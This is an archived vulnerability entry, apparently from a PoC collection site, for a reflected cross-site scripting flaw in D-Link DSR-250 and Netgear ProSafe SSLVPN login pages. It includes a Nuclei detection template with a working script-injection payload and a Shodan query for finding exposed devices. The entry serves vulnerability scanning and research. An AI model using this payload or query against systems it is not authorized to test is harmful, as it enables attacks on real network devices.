---
title: 'dlink-netgear-xss: Dlink DSR-250 and Netgear Prosafe - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: netgear
product: Dlink DSR-250 and Netgear Prosafe
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/dlink/dlink-netgear-xss.yaml
biupoc_url: https://poc.biu.life/ti/fkQdraX3-2muBNPINgpkaIZxYiMq-WWFUDZI-3AskhqHjHjD30RtDI3Mz4ZDKlIJhuyVCB5ZZxXUnwUDt7DTzvDWVlOQuwicvMSvc4vggW10CsfHUMz4RMM4KA
references:
- https://s4e.io/tools/dlink-dsr-250-and-netgear-prosafe-xss-vulnerability-detection-scanner
- https://github.com/vulnspace/nuclei-templates/blob/main/dlink-netgear-xss.yaml
---

# dlink-netgear-xss: Dlink DSR-250 and Netgear Prosafe - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/fkQdraX3-2muBNPINgpkaIZxYiMq-WWFUDZI-3AskhqHjHjD30RtDI3Mz4ZDKlIJhuyVCB5ZZxXUnwUDt7DTzvDWVlOQuwicvMSvc4vggW10CsfHUMz4RMM4KA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Dlink DSR-250 and Netgear Prosafe
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Dlink DSR-250 and Netgear Prosafe are vulnerable to reflected cross site scripting endpoint scgi-bin/platform.cgi in parameter SSLVPN.

## PoC

```yaml
id: dlink-netgear-xss

info:
  name: Dlink DSR-250 and Netgear Prosafe - Cross-Site Scripting
  author: gtrrnr,vulnspace
  severity: medium
  description: |
    Dlink DSR-250 and Netgear Prosafe are vulnerable to reflected cross site scripting endpoint scgi-bin/platform.cgi in parameter SSLVPN.
  reference:
    - https://www.encripto.no/forskning/whitepapers/Netgear_prosafe_advisory_june_2015.pdf
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:L/I:N/A:N
    cvss-score: 4.3
    cwe-id: CWE-80
  metadata:
    verified: true
    max-request: 1
    shodan-query: html:"DSR-250"
  tags: xss,dlink,dsr250,netgear,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/scgi-bin/platform.cgi?page=portalLogin.htm&portal=SSLVPN"><script>alert(document.domain)</script>'

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(response, "text/html")'
          - 'contains_any(body, "D-Link","Login.PortalName")'
          - 'contains(body, "value=\"SSLVPN\"><script>alert(document.domain)</script>")'
        condition: and
# digest: 4a0a0047304502202b70e399ddc4afb0aeab8c5998c6e5d5c85724a3fad3e825eafbfd0109a6a34f022100da4722ee280ccbf07576221261b2ce8ba358ced84050677cfbfc659d3ac382a9:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_dlink-netgear-xss-dlink-dsr-250-and-netgear-prosafe-cross-site-scripting.yaml`](../../pocs/2025/2025_dlink-netgear-xss-dlink-dsr-250-and-netgear-prosafe-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/dlink/dlink-netgear-xss.yaml
- https://s4e.io/tools/dlink-dsr-250-and-netgear-prosafe-xss-vulnerability-detection-scanner
- https://github.com/vulnspace/nuclei-templates/blob/main/dlink-netgear-xss.yaml
